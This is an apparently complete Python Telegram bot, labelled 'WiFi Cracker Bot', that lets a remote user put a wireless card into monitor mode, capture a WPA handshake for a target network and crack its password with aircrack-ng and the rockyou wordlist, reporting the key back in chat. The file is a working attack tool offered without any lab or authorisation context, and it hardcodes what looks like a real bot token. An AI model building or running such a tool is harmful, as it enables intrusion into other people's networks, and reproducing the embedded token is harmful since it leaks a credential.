import logging
import subprocess
import asyncio
from aiogram import Bot, Dispatcher, types
from aiogram.filters import Command
from aiogram.types import Message

# --- Configuration ---
# မင်းပေးထားတဲ့ Token ကို ဒီမှာ ထည့်ထားပြီးပြီ
BOT_TOKEN = "9164983593:AAEoNGx-0rS2ETuZX_ywh3zRyQt-kzHTbUo"
INTERFACE = "wlan0" 
WORDLIST = "/usr/share/wordlists/rockyou.txt" 

logging.basicConfig(level=logging.INFO)
bot = Bot(token=BOT_TOKEN)
dp = Dispatcher()

async def run_cmd(cmd):
 process = await asyncio.create_subprocess_exec(
 *cmd,
 stdout=asyncio.subprocess.PIPE,
 stderr=asyncio.subprocess.PIPE
 )
 stdout, stderr = await process.communicate()
 return stdout.decode(), stderr.decode()

@dp.message(Command("start"))
async def cmd_start(message: Message):
 await message.answer(
 "📡 **WiFi Cracker Bot Active**\n\n"
 "Commands:\n"
 "/monitor - Enable Monitor Mode\n"
 "/crack <BSSID>  - Start Cracking\n"
 "Example: `/crack AA:BB:CC:DD:EE:FF 6`"
 )

@dp.message(Command("monitor"))
async def cmd_monitor(message: Message):
 await message.answer("⚙️ Switching to Monitor Mode...")
 try:
 await run_cmd(["sudo", "airmon-ng", "start", INTERFACE])
 await message.answer(f"✅ Monitor Mode Enabled on `{INTERFACE}mon`")
 except Exception as e:
 await message.answer(f"❌ Error: {str(e)}")

@dp.message(Command("crack"))
async def cmd_crack(message: Message):
 args = message.text.split()
 if len(args) < 3:
 await message.answer("❌ Usage: `/crack <BSSID> `")
 return

 bssid = args[1]
 channel = args[2]
 cap_file = f"capture_{bssid.replace(':', '')}"
 mon_iface = INTERFACE + "mon"

 await message.answer(f"🚀 Attacking `{bssid}` on Channel {channel}...")

 # Capture Handshake
 capture_cmd = ["sudo", "airodump-ng", "--bssid", bssid, "--channel", channel, "-w", cap_file, mon_iface]
 subprocess.Popen(capture_cmd) 
 
 await message.answer("📡 Capturing handshake... (Wait 30s)")
 await asyncio.sleep(30) 

 # Crack
 await message.answer("🔑 Cracking password...")
 crack_cmd = ["aircrack-ng", "-w", WORDLIST, "-b", bssid, f"{cap_file}-01.cap"]
 stdout, stderr = await run_cmd(crack_cmd)

 if "KEY FOUND!" in stdout:
 for line in stdout.split('\n'):
 if "KEY: " in line:
 password = line.split("KEY: ")[-1].strip()
 await message.answer(f"🎉 **SUCCESS!**\nPassword: `{password}`")
 return
 
 await message.answer("❌ Failed. Password not in wordlist or handshake missing.")

async def main():
 await dp.start_polling(bot)

if __name__ == "__main__":
 asyncio.run(main())

